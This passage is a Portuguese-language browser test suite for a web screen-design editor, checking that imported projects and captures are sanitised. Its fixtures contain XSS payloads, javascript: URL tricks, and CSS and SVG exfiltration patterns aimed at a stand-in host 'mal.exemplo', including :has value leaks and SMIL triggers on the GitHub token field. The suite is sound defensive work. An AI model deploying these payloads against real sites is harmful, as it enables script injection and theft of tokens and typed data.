// O que vem de fora (captura do favorito ou por link, projeto .json) não pode rodar script nem carregar CSS de fora
// dentro do Studio: lá ficam o projeto e o token do GitHub (localStorage).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { abrirEstudio } from './helpers/estudio.js';

const MAL = '"><img src=x onerror="window.X=1">';

async function caso(nome, fn, { esperado } = {}){
  test(nome, async () => {
    const { browser, page, erros } = await abrirEstudio();
    try { await fn(page); assert.deepEqual(erros.filter(e => !esperado?.test(e)), []); } finally { await browser.close(); }
  });
}

// Abre um projeto pelo mesmo caminho do botão Importar → Do computador
async function abrirJson(page, projeto){
  await page.setInputFiles('#fileOpen', { name: 'p.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(projeto)) });
  await page.waitForFunction(() => document.querySelector('#toast')?.textContent.includes('Projeto aberto'));
}
const el = (kind, extra = {}) => ({ id: 'e' + Math.random().toString(36).slice(2, 8), name: kind, kind, tag: 'div', x: 10, y: 10, w: 80, h: 40, p: {}, ...extra });
const projeto = (els, extra = {}) => ({ name: 'Teste', screens: [{ id: 'tela1', name: 'T', w: 400, h: 300, fill: { type: 'solid', c1: '#ffffff' }, els }], ...extra });
// Seleciona cada elemento, um de cada vez, para o Inspetor desenhar o cabeçalho dele
const selecionarCada = page => page.evaluate(async () => {
  for (const e of scr().els) { sel = [e.id]; render(); await new Promise(r => setTimeout(r, 30)); }
});

caso('captura com kind estranho: o elemento é descartado e nada roda', async page => {
  await page.evaluate(m => importCapture({ editorTelasCaptura: 1, screen: { name: 'x', w: 400, h: 300, fill: {}, els: [
    { kind: `<img src=x onerror="window.X=1">${m}`, x: 0, y: 0, w: 50, h: 50, p: {} },
    { kind: 'box', x: 60, y: 0, w: 50, h: 50, p: {} },
  ] } }), MAL);
  await selecionarCada(page);
  await page.waitForTimeout(200);
  assert.equal(await page.evaluate(() => window.X), undefined);
  assert.deepEqual(await page.evaluate(() => scr().els.map(e => e.kind)), ['box']);
});

caso('projeto .json com id estranho: o id é trocado e o vínculo continua apontando para a tela', async page => {
  const p = projeto([el('box', { id: MAL, p: { link: MAL + 'b' } })]);
  p.screens.push({ id: MAL + 'b', name: 'Destino', w: 400, h: 300, fill: { type: 'solid', c1: '#ffffff' }, els: [el('text', { id: MAL + 'c', group: MAL })] });
  await abrirJson(page, p);
  await selecionarCada(page);
  await page.evaluate(() => { go(project.screens[1].id); });
  await selecionarCada(page);
  await page.waitForTimeout(200);
  const r = await page.evaluate(() => ({
    X: window.X,
    ids: project.screens.flatMap(s => [s.id, ...s.els.map(e => e.id)]),
    link: project.screens[0].els[0].p.link, destino: project.screens[1].id,
    group: project.screens[1].els[0].group,
  }));
  assert.equal(r.X, undefined);
  for (const id of r.ids) assert.match(id, /^[\w-]{1,40}$/);
  assert.equal(r.link, r.destino, 'o vínculo segue a tela renomeada');
  assert.equal(r.group, undefined);
});

caso('projeto .json com cor, valor ou tamanho estranho: o desenho não abre brecha', async page => {
  await abrirJson(page, projeto([
    el('progress', { p: { value: '5%"><img src=x onerror="window.X=1">', color: MAL } }),
    el('icon', { p: { icon: 'star', sw: MAL } }),
    el('image', { p: { src: 'data:image/gif;base64,R0lGODlhAQABAAAAACw=', fit: 'cover"><img src=x onerror="window.X=1">' } }),
    el('box', { p: { fill: { type: 'linear', angle: 90, c1: '#fff', c2: '#000', stops: [{ c: '#fff', pos: MAL }, { c: '#000', pos: 100 }] } } }),
  ], { minhas: [{ name: 'm', kind: 'progress', tag: 'div', x: 0, y: 0, w: MAL, h: 10, p: { color: MAL } }] }));
  await selecionarCada(page);
  await page.evaluate(() => renderMinhas());
  await page.waitForTimeout(200);
  assert.equal(await page.evaluate(() => window.X), undefined);
});

caso('projeto .json com SVG que tem onerror: limpo no editor e no HTML exportado', async page => {
  await abrirJson(page, projeto([
    el('svg', { p: { svg: '<svg viewBox="0 0 10 10"><image href="x" onerror="window.X=1"/></svg>' } }),
    el('merge', { pw: 80, ph: 40, p: {}, parts: [el('svg', { p: { svg: '<svg><image href="y" onerror="window.X=2"/></svg>' } }), el(MAL)] }),
  ]));
  await page.waitForTimeout(300);
  const r = await page.evaluate(() => {
    const doc = new DOMParser().parseFromString(exportHTML(), 'text/html');
    return { X: window.X, on: [...doc.querySelectorAll('*')].some(n => [...n.attributes].some(a => /^on/i.test(a.name))),
      partes: project.screens[0].els[1].parts.map(c => c.kind) };
  });
  assert.equal(r.X, undefined);
  assert.equal(r.on, false, 'nenhum atributo on* no HTML exportado');
  assert.deepEqual(r.partes, ['svg'], 'peça mesclada com kind estranho sai');
});

caso('Prévia em nova aba: o projeto roda isolado, sem acesso aos dados do Studio', async page => {
  await page.evaluate(() => { addAt('c:h1', 200, 100); commit(); render(); });
  await page.click('#top [data-act=preview]');   // a Prévia abre o painel; a nova aba sai dele
  const [pop] = await Promise.all([page.waitForEvent('popup'), page.click('#previa [data-pv="aba"]')]);
  await pop.waitForLoadState();
  const frames = await pop.$$('iframe');
  assert.equal(frames.length, 1);
  assert.equal(await frames[0].getAttribute('sandbox'), 'allow-scripts');
  const dentro = pop.frames()[1];
  await dentro.waitForSelector('section.screen');
  assert.equal(await dentro.evaluate(() => { try { localStorage.length; return 'abriu'; } catch { return 'bloqueado'; } }), 'bloqueado');
  assert.match(await dentro.textContent('section.screen'), /\S/, 'a tela aparece');
});

caso('fontes só dos serviços conhecidos, na captura e no projeto aberto', async page => {
  const pedidos = []; page.on('request', r => pedidos.push(r.url()));
  await page.evaluate(() => importCapture({ editorTelasCaptura: 1, screen: { name: 'x', w: 400, h: 300, fill: {}, els: [] },
    fontLinks: ['https://mal.exemplo/x.css', 'https://fonts.googleapis.com/css2?family=Inter', 'https://fonts.googleapis.com.mal.exemplo/y.css'] }));
  assert.deepEqual(await page.evaluate(() => project.fontLinks), ['https://fonts.googleapis.com/css2?family=Inter']);
  await abrirJson(page, projeto([el('box')], { fontLinks: ['https://mal.exemplo/z.css', 'https://fonts.bunny.net/css?family=a'] }));
  assert.deepEqual(await page.evaluate(() => project.fontLinks), ['https://fonts.bunny.net/css?family=a']);
  assert.equal(await page.evaluate(() => [...document.querySelectorAll('link[rel=stylesheet]')].some(l => /mal\.exemplo/.test(l.href))), false);
  assert.deepEqual(pedidos.filter(u => /mal\.exemplo/.test(u)), []);
});

caso('token lembrado não fica escrito no HTML do diálogo', async page => {
  await page.evaluate(() => { localStorage.setItem(GH.tokKey, 'ghp_segredo123'); showGithub(); });
  assert.equal(await page.getAttribute('#ghTok', 'value'), null);
  assert.equal(await page.inputValue('#ghTok'), 'ghp_segredo123');
  assert.equal(await page.evaluate(() => document.querySelector('#mbox').innerHTML.includes('ghp_segredo123')), false);
});

caso('projeto normal abre igual ao que foi salvo', async page => {
  await page.evaluate(() => { addAt('c:h1', 200, 100); addAt('s:rect', 100, 200); guardarOriginal(scr()); scr().origem = { url: 'https://site.teste/', raiz: 'https://site.teste/' }; scr().els[0].p.href = '/sobre'; scr().els[0].p.linkSem = 'nenhuma'; scr().els[0].p.text = 'Editado'; commit(); render(); });
  const antes = await page.evaluate(() => JSON.stringify(project));
  await abrirJson(page, JSON.parse(antes));
  assert.equal(await page.evaluate(() => JSON.stringify(project)), antes);
});

caso('CSP: script injetado por fora da limpeza não roda, e o script do HTML exportado está liberado', async page => {
  await page.evaluate(() => { document.body.insertAdjacentHTML('beforeend', '<img src="x" onerror="window.Y=1">'); });
  await page.waitForTimeout(300);
  assert.equal(await page.evaluate(() => window.Y), undefined, 'onerror bloqueado pela CSP');
  const { csp, scripts } = await page.evaluate(() => {
    const doScript = h => h.slice(h.lastIndexOf('<script>') + 8, h.lastIndexOf('</script>'));
    return { csp: document.querySelector('meta[http-equiv="Content-Security-Policy"]').content,
      scripts: { exportado: doScript(exportHTML()), previa: doScript(exportHTML(undefined, { semAjuste: true })) } }; });
  for (const [qual, script] of Object.entries(scripts)) {
    const hash = "'sha256-" + createHash('sha256').update(script, 'utf8').digest('base64') + "'";
    assert.ok(csp.includes(hash), `mudou o script ${qual} de exportHTML: troque o hash dele na CSP de editor-telas/index.html por ${hash}`);
  }
  // o único endereço de fora liberado é o do Web Analytics do Cloudflare, que ele injeta na página publicada
  assert.deepEqual(csp.match(/https?:\/\/[^\s;']+/g), ['https://static.cloudflareinsights.com/beacon.min.js/']);
}, { esperado: /Content Security Policy/ });   // o aviso do bloqueio no console é a prova de que a CSP agiu

caso('Prévia em nova aba: a navegação entre telas continua funcionando', async page => {
  await page.evaluate(() => {
    addAt('c:h1', 200, 100); const b = newScreen('Segunda', 390, 844); project.screens.push(b);
    byId(sel[0]).p.link = b.id; commit(); render();
  });
  await page.click('#top [data-act=preview]');   // a Prévia abre o painel; a nova aba sai dele
  const [pop] = await Promise.all([page.waitForEvent('popup'), page.click('#previa [data-pv="aba"]')]);
  await pop.waitForLoadState();
  const dentro = pop.frames()[1];
  await dentro.waitForSelector('[data-go]');
  await dentro.$eval('[data-go]', n => n.click());   // clique direto: na tela escalada, outra camada pode ficar por cima
  assert.equal(await dentro.evaluate(() => [...document.querySelectorAll('.screen')].filter(s => !s.hidden).length), 1);
  assert.equal(await dentro.evaluate(() => [...document.querySelectorAll('.screen')].at(-1).hidden), false, 'foi para a tela nova');
});

caso('SVG com <style> que busca CSS de fora e href animado para javascript: saem limpos', async page => {
  const pedidos = []; page.on('request', r => pedidos.push(r.url()));
  await abrirJson(page, projeto([el('svg', { p: { svg: '<svg viewBox="0 0 10 10"><style>@import url(https://mal.exemplo/a.css); rect{fill:url(https://mal.exemplo/b.png)}</style><a href="java&#9;script:alert(1)"><rect width="10" height="10"/></a><a><animate attributeName="href" values="javascript:alert(2)"/></a></svg>' } })]));
  await page.waitForTimeout(300);
  const svg = await page.evaluate(() => scr().els[0].p.svg);
  assert.doesNotMatch(svg, /mal\.exemplo|javascript|animate/i);
  assert.deepEqual(pedidos.filter(u => /mal\.exemplo/.test(u)), []);
});

caso('fundo, rotação e guias estranhos: viram valor seguro e nada roda', async page => {
  const p = projeto([el('box', { p: { rot: MAL, fill: { type: 'pattern', pat: 'dots', c1: MAL, c2: '#000' } } })]);
  p.screens[0].fill = { type: 'pattern', pat: 'dots', c1: MAL, c2: '#000' };
  p.screens[0].guides = [{ o: 'h', pos: '10px' + MAL }, { o: 'v', pos: 40 }];
  await abrirJson(page, p);
  await page.evaluate(() => { sel = []; render(); });
  await page.check('#rulOn').catch(() => page.evaluate(() => { const c = document.querySelector('#rulOn'); c.checked = true; c.dispatchEvent(new Event('change')); }));
  await selecionarCada(page);
  await page.waitForTimeout(200);
  assert.equal(await page.evaluate(() => window.X), undefined);
  assert.deepEqual(await page.evaluate(() => scr().guides), [{ o: 'v', pos: 40 }]);
  assert.equal(await page.evaluate(() => typeof scr().els[0].p.rot), 'number');
});

caso('id de tela repetido: os vínculos continuam na primeira tela', async page => {
  const p = projeto([el('box', { p: { link: 'dup' } })]);
  p.screens.push({ id: 'dup', name: 'A', w: 400, h: 300, fill: { type: 'solid', c1: '#fff' }, els: [] }, { id: 'dup', name: 'B', w: 400, h: 300, fill: { type: 'solid', c1: '#fff' }, els: [] });
  await abrirJson(page, p);
  assert.equal(await page.evaluate(() => project.screens[0].els[0].p.link === project.screens[1].id), true);
});

caso('SVG com HTML dentro de <desc>/<title> e CSS com escape: nada de fora carrega, o estilo do SVG continua e não vale fora dele', async page => {
  const pedidos = []; page.on('request', r => pedidos.push(r.url()));
  const svg = '<svg viewBox="0 0 10 10"><desc><link rel="stylesheet" href="https://mal.exemplo/desc.css"></desc>' +
    '<title><iframe srcdoc="oi"></iframe>Título</title>' +
    '<style>@\\69mport "https://mal.exemplo/imp.css"; #ghRepo{background:u\\72l(https://mal.exemplo/u.png)} ' +
    '.b{background-image:image-set("https://mal.exemplo/is.png" 1x)} @font-face{font-family:x;src:url(https://mal.exemplo/f.woff2)} .a{fill:red}</style>' +
    '<rect class="a" width="10" height="10"/></svg>';
  await abrirJson(page, projeto([el('svg', { p: { svg } })], { fontFaces: ['@font-face{font-family:"Y";src:url(https://mal.exemplo/y.woff2);unicode-range:U+0041}'] }));
  await page.evaluate(() => showGithub());
  await page.waitForTimeout(400);
  const r = await page.evaluate(() => ({ svg: scr().els[0].p.svg, faces: project.fontFaces, html: document.querySelectorAll('#stage iframe, #stage link').length,
    fill: getComputedStyle(document.querySelector('#stage rect.a')).fill, fora: getComputedStyle(document.querySelector('#ghRepo')).backgroundImage }));
  assert.deepEqual(pedidos.filter(u => /mal\.exemplo\/(desc|imp|u|is|f)\./.test(u)), []);
  assert.equal(r.html, 0, 'nenhum <link> ou <iframe> HTML dentro do SVG');
  assert.doesNotMatch(r.svg, /<style/, 'as regras viram style="" de cada nó');
  assert.equal(r.fill, 'rgb(255, 0, 0)', 'a regra própria do SVG continua valendo nele');
  assert.equal(r.fora, 'none', 'e não vale fora dele');
  assert.doesNotMatch(r.faces.join(' '), /unicode-range/i);
});

caso('p.font de .json com caractere estranho fica só com letras, números, espaço e hífen', async page => {
  await abrirJson(page, projeto([el('text', { p: { text: 'Oi', font: "Inter');} body{x:url(https://mal.exemplo/a)" } })]));
  assert.match(await page.evaluate(() => scr().els[0].p.font), /^[\w\s-]+$/);
});

caso('<style> de SVG com seletor que testa a página (:has) ou url() numa variável não lê nada da tela', async page => {
  const pedidos = []; page.on('request', r => pedidos.push(r.url()));
  const svg = '<svg viewBox="0 0 10 10"><style>' +
    ':root:has(#right input[data-k="name"][value^="S"]) :scope .r{--a:u\\72l(https://mal.exemplo/leak-S);background-image:var(--a)} ' +
    'text:is(:root:has(#right input[value^="S"]) *){font-family:LeakS} .r{fill:blue}</style><rect class="r" width="10" height="10"/><text class="r">S</text></svg>';
  await abrirJson(page, projeto([el('svg', { name: 'Segredo', p: { svg } })], { fontFaces: ['@font-face{font-family:LeakS;src:url(https://mal.exemplo/fonte-S.woff2)}'] }));
  await selecionarCada(page);
  await page.waitForTimeout(400);
  assert.deepEqual(pedidos.filter(u => /mal\.exemplo/.test(u)), []);
  assert.equal(await page.evaluate(() => getComputedStyle(document.querySelector('#stage rect')).fill), 'rgb(0, 0, 255)');
});

caso('limpar o SVG duas vezes dá o mesmo resultado, e o estilo de um SVG capturado continua depois de recarregar', async page => {
  const svg = '<svg viewBox="0 0 10 10"><style>.cls-1{fill:#00ff00} .cls-1.b{fill:#ff00ff}</style><rect class="cls-1" width="5" height="5"/><rect class="cls-1 b" x="5" width="5" height="5"/></svg>';
  const r1 = await page.evaluate(s => { const a = cleanSVG(s); return { a, b: cleanSVG(a) }; }, svg);
  assert.equal(r1.b, r1.a);
  await page.evaluate(s => importCapture({ editorTelasCaptura: 1, screen: { name: 'x', w: 400, h: 300, fill: {}, els: [{ kind: 'svg', x: 0, y: 0, w: 100, h: 100, p: { svg: s } }] } }), svg);
  await page.waitForTimeout(500);   // salvar no localStorage tem espera de 400 ms
  await page.reload(); await page.waitForSelector('body[data-pronto]');
  await page.evaluate(() => go(project.screens.at(-1).id));
  const cores = await page.evaluate(() => [...document.querySelectorAll('#stage rect')].map(n => getComputedStyle(n).fill));
  assert.deepEqual(cores, ['rgb(0, 255, 0)', 'rgb(255, 0, 255)'], 'a regra de baixo vence a de cima');
});

caso('@font-face refeito: unicode-range com escape some, e fica só o que desenha a fonte', async page => {
  const r = await page.evaluate(() => [cleanFontFace('@font-face{font-family:"Minha";src:url(https://mal.exemplo/a.woff2);unicod\\65-range:U+61;font-weight:700}'),
    cleanFontFace('@font-face{font-family:x}')]);
  assert.doesNotMatch(r[0], /range|U\+61/i);
  assert.match(r[0], /font-family: "?Minha"?; src: url\("?https:\/\/mal\.exemplo\/a\.woff2"?\); font-weight: 700/);
  assert.equal(r[1], null, 'sem src não entra');
});

caso('CSS livre do fundo não abre outra declaração (position:fixed por cima da tela), mas data: com ; continua', async page => {
  const r = await page.evaluate(() => [cleanCSS('red;position:fixed;inset:0;z-index:99'), cleanCSS('url("data:image/svg+xml;base64,AAA=") center/cover, red'), cleanCSS('red/**/;\\3b top:0')]);
  assert.equal(r[0], 'redposition:fixedinset:0z-index:99');
  assert.equal(r[1], 'url("data:image/svg+xml;base64,AAA=") center/cover, red');
  assert.doesNotMatch(r[2], /[;\\]|\/\*/);
});

caso('fundo e máscara em CSS livre que tentam abrir outra declaração (parênteses, quebra de linha) ficam vazios', async page => {
  const r = await page.evaluate(() => [
    cssFundo('url(((( ); position: fixed; left:0; top:0; width:100vw; height:100vh; z-index:2147483647'),
    cssFundo("red '\n; position: fixed; inset:0; x: '"),
    cssMascara('url(((( ); position: fixed; inset:0'),
    cssFundo('linear-gradient(90deg, red, blue), url("data:image/svg+xml;base64,AAA=") center/cover'),
    cssMascara('url("data:image/svg+xml;base64,AAA=") center / contain no-repeat'),
  ]);
  assert.deepEqual(r.slice(0, 3), ['', '', '']);
  assert.match(r[3], /linear-gradient/); assert.match(r[4], /data:image/);
});

caso('SVG com style de posição na raiz não sai da caixa do elemento', async page => {
  await abrirJson(page, projeto([el('svg', { x: 10, y: 10, w: 50, h: 50, p: { svg: '<svg style="position:fixed;left:-5000px;top:-5000px;width:20000px;height:20000px;z-index:2147483647" viewBox="0 0 10 10"><rect width="10" height="10" fill="red"/></svg>' } })]));
  const r = await page.evaluate(() => { const n = document.querySelector('#stage .el'), b = n.getBoundingClientRect(), vp = document.querySelector('#vp').getBoundingClientRect();
    const fora = document.elementFromPoint(vp.right - 20, vp.bottom - 20); return { contido: getComputedStyle(n).contain, foraEhSvg: !!fora?.closest('#stage svg') }; });
  assert.match(r.contido, /paint/);
  assert.equal(r.foraEhSvg, false, 'longe da caixa, o clique não cai no SVG');
});

caso('@font-face com o nome de uma fonte da interface e imagem do repositório com aspas não entram', async page => {
  const r = await page.evaluate(() => cleanFontFace('@font-face{font-family:"Inter";src:url(https://mal.exemplo/a.woff2)}'));
  assert.equal(r, null);
  await abrirJson(page, projeto([el('box')], { imagensRepo: [{ nome: 'a', src: 'data:image/png;base64,AA");position:fixed', w: 1, h: 1 }, { nome: 'b', src: 'data:image/png;base64,AAAA', w: 1, h: 1 }] }));
  assert.deepEqual(await page.evaluate(() => project.imagensRepo.map(m => m.nome)), ['b']);
});

caso('palavras que começam com "javascript" continuam (só o esquema javascript: sai)', async page => {
  const r = await page.evaluate(() => ({ svg: cleanSVG('<svg viewBox="0 0 10 10" aria-label="JavaScript"><defs><linearGradient id="javascript-grad"><stop offset="0" stop-color="#f7df1e"/></linearGradient></defs><rect width="10" height="10" fill="url(#javascript-grad)"/></svg>'),
    nomes: ['javascript.png', 'JavaScript', 'vbscript-guia.html'].map(urlPerigosa), esquemas: ['javascript:x', 'java\tscript:x', 'VBScript:x', 'data:text/html,x'].map(urlPerigosa) }));
  assert.match(r.svg, /id="sv-javascript-grad"/); assert.match(r.svg, /fill="url\(#sv-javascript-grad\)"/); assert.match(r.svg, /aria-label="JavaScript"/);
  assert.deepEqual(r.nomes, [false, false, false]); assert.deepEqual(r.esquemas, [true, true, true, true]);
});

caso('imagem capturada com data:SVG entre aspas continua aparecendo', async page => {
  const src = 'data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10" fill="red"/></svg>';
  await page.evaluate(src => importCapture({ editorTelasCaptura: 1, screen: { name: 'x', w: 400, h: 300, fill: {}, els: [{ kind: 'image', x: 0, y: 0, w: 50, h: 50, p: { src } }] } }), src);
  const r = await page.evaluate(async () => { const img = document.querySelector('#stage img'); await img.decode().catch(() => {}); return { src: scr().els[0].p.src, w: img.naturalWidth }; });
  assert.doesNotMatch(r.src, /"/); assert.match(r.src, /^data:image\/svg\+xml,/);
  assert.equal(r.w, 10, 'a imagem carrega');
});

caso('peça mesclada mantém a sombra; SVG dentro do mesclado fica preso na caixa dele', async page => {
  await abrirJson(page, projeto([el('merge', { x: 20, y: 20, w: 100, h: 50, pw: 100, ph: 50, p: {}, parts: [
    el('box', { x: 0, y: 0, w: 40, h: 40, p: { fill: { type: 'solid', c1: '#333' }, shadow: { on: true, inset: false, x: 0, y: 30, blur: 0, spread: 0, c: '#000000', a: 1, soft: 1 } } }),
    el('svg', { x: 50, y: 0, w: 40, h: 40, p: { svg: '<svg style="position:fixed;inset:0;width:5000px;height:5000px" viewBox="0 0 1 1"><rect width="1" height="1"/></svg>' } }),
  ] })]));
  const r = await page.evaluate(() => { const m = document.querySelector('#stage .el'), pecas = m.querySelectorAll(':scope > div > div');
    return { mescla: getComputedStyle(m).contain, peca0: getComputedStyle(pecas[0]).contain, peca1: getComputedStyle(pecas[1]).contain }; });
  assert.doesNotMatch(r.mescla, /paint/, 'o mesclado não corta a sombra das peças');
  assert.doesNotMatch(r.peca0, /paint/); assert.match(r.peca1, /paint/);
});

caso('@font-face com nome de fonte de emoji ou do --mono da interface não entra; regra mais específica do SVG vence', async page => {
  const r = await page.evaluate(() => ({ faces: ['Space Mono', 'Segoe UI Emoji', 'Noto Color Emoji'].map(f => cleanFontFace(`@font-face{font-family:"${f}";src:url(https://mal.exemplo/a.woff2)}`)),
    ajuste: cleanFontFace('@font-face{font-family:"Minha Reserva";src:local(Arial);size-adjust:105%}'),
    svg: cleanSVG('<svg viewBox="0 0 10 10"><style>#a{fill:red} rect{fill:blue} .c{animation:gira 1s}</style><rect id="a" class="c" width="10" height="10"/></svg>') }));
  assert.deepEqual(r.faces, [null, null, null]);
  assert.match(r.ajuste, /size-adjust: 105%/);
  assert.match(r.svg, /fill: blue; fill: red/, 'o id vence o tipo mesmo vindo antes');
  assert.doesNotMatch(r.svg, /animation/, 'sem o @keyframes, animation-* também sai');
});

caso('vínculo de projeto antigo com id de tela em número continua', async page => {
  const p = projeto([el('box', { p: { link: 2 } })]);
  p.screens.push({ id: 2, name: 'Dois', w: 400, h: 300, fill: { type: 'solid', c1: '#fff' }, els: [] });
  await abrirJson(page, p);
  assert.equal(await page.evaluate(() => project.screens[0].els[0].p.link === project.screens[1].id && project.screens[1].id === '2'), true);
});

caso('estilo padrão do .json passa pela limpeza antes de ir para os elementos novos', async page => {
  await abrirJson(page, projeto([el('box')], { styles: {
    shape: { grupos: ['fill', 'outro'], props: { fill: { type: 'raw', css: 'red;position:fixed;left:-5000px;top:-5000px;width:20000px;height:20000px;z-index:2147483647' }, zIndex: 99 } },
    text: { grupos: ['fonte'], props: { font: "Inter');} body{x:url(https://mal.exemplo/a)" } },
    lixo: { grupos: ['x'], props: { a: 1 } },
  } }));
  const r = await page.evaluate(() => { const S = scr(); addAt('s:rect', 200, 150); const f = byId(sel[0]); addAt('c:p', 100, 100); const t = byId(sel[0]); render();
    const n = document.querySelector(`#stage [data-id="${f.id}"]`);
    return { styles: project.styles, pos: getComputedStyle(n).position, font: t.p.font }; });
  assert.notEqual(r.pos, 'fixed');
  assert.deepEqual(Object.keys(r.styles).sort(), ['shape', 'text']);
  assert.deepEqual(r.styles.shape.grupos, ['fill']);
  assert.equal(r.styles.shape.props.zIndex, undefined);
  assert.match(r.styles.text.props.font, /^[\w\s-]+$/);
});

caso('estilo padrão normal criado no Studio volta igual depois de salvar e abrir', async page => {
  const antes = await page.evaluate(() => { project.styles = { shape: { grupos: ['fill', 'cantos'], props: { fill: { type: 'linear', c1: '#ff0000', c2: '#0000ff', angle: 90 }, radius: 12 } },
    text: { grupos: ['fonte', 'cor'], props: { font: 'Space Grotesk', color: '#123456' } } }; commit(); return JSON.stringify(project); });
  await abrirJson(page, JSON.parse(antes));
  assert.equal(await page.evaluate(() => JSON.stringify(project)), antes);
});

caso('parêntese aberto num valor não desfaz a contenção do SVG', async page => {
  const svg = '<svg style="position:fixed;inset:0;width:100vw;height:100vh" viewBox="0 0 1 1"><rect width="1" height="1" fill="red"/></svg>';
  await abrirJson(page, projeto([el('svg', { x: 10, y: 10, w: 50, h: 50, p: { color: 'rgb(', svg } }), el('svg', { x: 100, y: 10, w: 50, h: 50, p: { fill: { type: 'raw', css: 'linear-gradient(red, blue' }, svg } })]));
  const r = await page.evaluate(() => { const ns = [...document.querySelectorAll('#stage .el')], vp = document.querySelector('#vp').getBoundingClientRect();
    const fora = document.elementFromPoint(vp.right - 20, vp.bottom - 20);
    return { contain: ns.map(n => getComputedStyle(n).contain), foraEhSvg: !!fora?.closest('#stage svg'), color: scr().els[0].p.color, css: scr().els[1].p.fill.css }; });
  assert.deepEqual(r.contain.map(c => /paint/.test(c)), [true, true]);
  assert.equal(r.foraEhSvg, false);
  assert.notEqual(r.color, 'rgb('); assert.equal(r.css, '');
});

caso('animação de SVG não ouve o campo do token nem outro elemento do Studio', async page => {
  const pedidos = []; page.on('request', r => pedidos.push(r.url()));
  const svg = '<svg viewBox="0 0 10 10"><rect width="10" height="10">' +
    '<set attributeName="mask" to="url(https://mal.exemplo/foco.svg)" begin="ghTok.focus"/>' +
    '<set attributeName="filter" to="url(https://mal.exemplo/tecla.svg)" begin="ghTok.keydown; 2s"/>' +
    '<animate attributeName="opacity" from="1" to="0.5" dur="1s" begin="0s; click" end="indefinite"/></rect></svg>';
  await abrirJson(page, projeto([el('svg', { p: { svg } })]));
  const limpo = await page.evaluate(() => scr().els[0].p.svg);
  assert.doesNotMatch(limpo, /ghTok/); assert.match(limpo, /begin="0s; click"/, 'tempo e evento do próprio elemento ficam');
  await page.evaluate(() => showGithub());
  await page.evaluate(() => { document.querySelector('#ghMais').open = true; }); await page.click('#ghTok'); await page.keyboard.type('abc'); await page.waitForTimeout(400);
  assert.deepEqual(pedidos.filter(u => /mal\.exemplo/.test(u)), []);
});

caso('id do SVG igual ao de uma peça do Studio não toma o lugar dela', async page => {
  await abrirJson(page, projeto([el('svg', { p: { svg: '<svg viewBox="0 0 10 10"><defs><linearGradient id="mbox"><stop offset="0" stop-color="red"/></linearGradient></defs><rect id="right" width="10" height="10" fill="url(#mbox)"/><use href="#right"/></svg>' } })]));
  const r = await page.evaluate(() => { showImportar(); return { modal: document.querySelector('#modal .box').textContent.length, unico: document.querySelectorAll('#mbox').length, svg: scr().els[0].p.svg }; });
  assert.ok(r.modal > 10, 'o Importar abre com conteúdo'); assert.equal(r.unico, 1);
  assert.match(r.svg, /fill="url\(#sv-mbox\)"/); assert.match(r.svg, /href="#sv-right"/);
});

caso('tag estranha vira div e travas de seção estranhas não quebram o Inspetor', async page => {
  await abrirJson(page, projeto([el('text', { tag: 'script', p: { text: 'x' } }), el('box', { tag: 'iframe', lockedSecs: { a: 1 } })], { rulerUnit: 'constructor' }));
  await selecionarCada(page);
  const r = await page.evaluate(() => ({ tags: scr().els.map(e => e.tag), travas: scr().els[1].lockedSecs, regua: project.rulerUnit, html: exportHTML() }));
  assert.deepEqual(r.tags, ['div', 'div']); assert.deepEqual(r.travas, []); assert.equal(r.regua, undefined);
  assert.doesNotMatch(r.html.replace(/<script>[\s\S]*?<\/script>\s*<\/body>/, ''), /<script|<iframe/);
});

caso('gradiente, recorte e filtro internos por classe no <style> do SVG continuam, também depois de recarregar', async page => {
  const svg = '<svg viewBox="0 0 30 10"><defs><linearGradient id="lg"><stop offset="0" stop-color="#ff0000"/><stop offset="1" stop-color="#0000ff"/></linearGradient>' +
    '<clipPath id="cp"><rect width="5" height="5"/></clipPath><filter id="f"><feGaussianBlur stdDeviation="1"/></filter></defs>' +
    '<style>.cls-1{fill:url(#lg)} .cls-2{clip-path:url(#cp)} .cls-3{filter:url(#f)} .cls-4{fill:url(https://mal.exemplo/x.svg#a)}</style>' +
    '<rect class="cls-1" width="10" height="10"/><rect class="cls-2" x="10" width="10" height="10"/><rect class="cls-3 cls-4" x="20" width="10" height="10"/></svg>';
  await page.evaluate(s => importCapture({ editorTelasCaptura: 1, screen: { name: 'x', w: 400, h: 300, fill: {}, els: [{ kind: 'svg', x: 0, y: 0, w: 300, h: 100, p: { svg: s } }] } }), svg);
  const ler = () => page.evaluate(() => { const r = [...document.querySelectorAll('#stage rect[class]')].map(n => getComputedStyle(n));
    return { fill: r[0].fill, clip: r[1].clipPath, filtro: r[2].filter, fora: scr().els.at(-1).p.svg.includes('mal.exemplo') }; });
  const antes = await ler();
  assert.match(antes.fill, /url\("?#sv-lg"?\)/); assert.match(antes.clip, /url\("?#sv-cp"?\)/); assert.match(antes.filtro, /url\("?#sv-f"?\)/);
  assert.equal(antes.fora, false, 'url de fora numa regra continua saindo');
  await page.waitForTimeout(500); await page.reload(); await page.waitForSelector('body[data-pronto]');
  await page.evaluate(() => go(project.screens.at(-1).id));
  assert.deepEqual(await ler(), antes);
});

caso('face de fonte com nome de fonte do seletor não entra; SMIL comum (.5s, relógio, encadeado) continua', async page => {
  const r = await page.evaluate(() => ({ roboto: cleanFontFace('@font-face{font-family:"Roboto";src:url(https://mal.exemplo/p.woff2)}'),
    arial: cleanFontFace('@font-face{font-family:Arial;src:url(https://mal.exemplo/a.woff2)}'),
    svg: cleanSVG('<svg viewBox="0 0 10 10"><title id="t">Carregando</title><g aria-labelledby="t"><rect width="10" height="10">' +
      '<animate id="a1" attributeName="opacity" values="1;0" dur=".5s" begin="0;a2.end+0.25s"/><animate id="a2" attributeName="x" values="0;1" dur="1s" begin="a1.end"/>' +
      '<set attributeName="y" to="1" begin=".5s"/><set attributeName="width" to="5" begin="00:00:01"/></rect></g></svg>') }));
  assert.equal(r.roboto, null); assert.equal(r.arial, null);
  assert.equal((r.svg.match(/<(animate|set)\b/g) || []).length, 4, 'as quatro animações ficam');
  assert.match(r.svg, /begin="0;sv-a2\.end\+0\.25s"/); assert.match(r.svg, /begin="sv-a1\.end"/);
  assert.match(r.svg, /aria-labelledby="sv-t"/);
});

caso('CSS if() não escolhe recurso pelo zoom do canvas (fundo, máscara e SVG)', async page => {
  const pedidos = []; page.on('request', r => pedidos.push(r.url()));
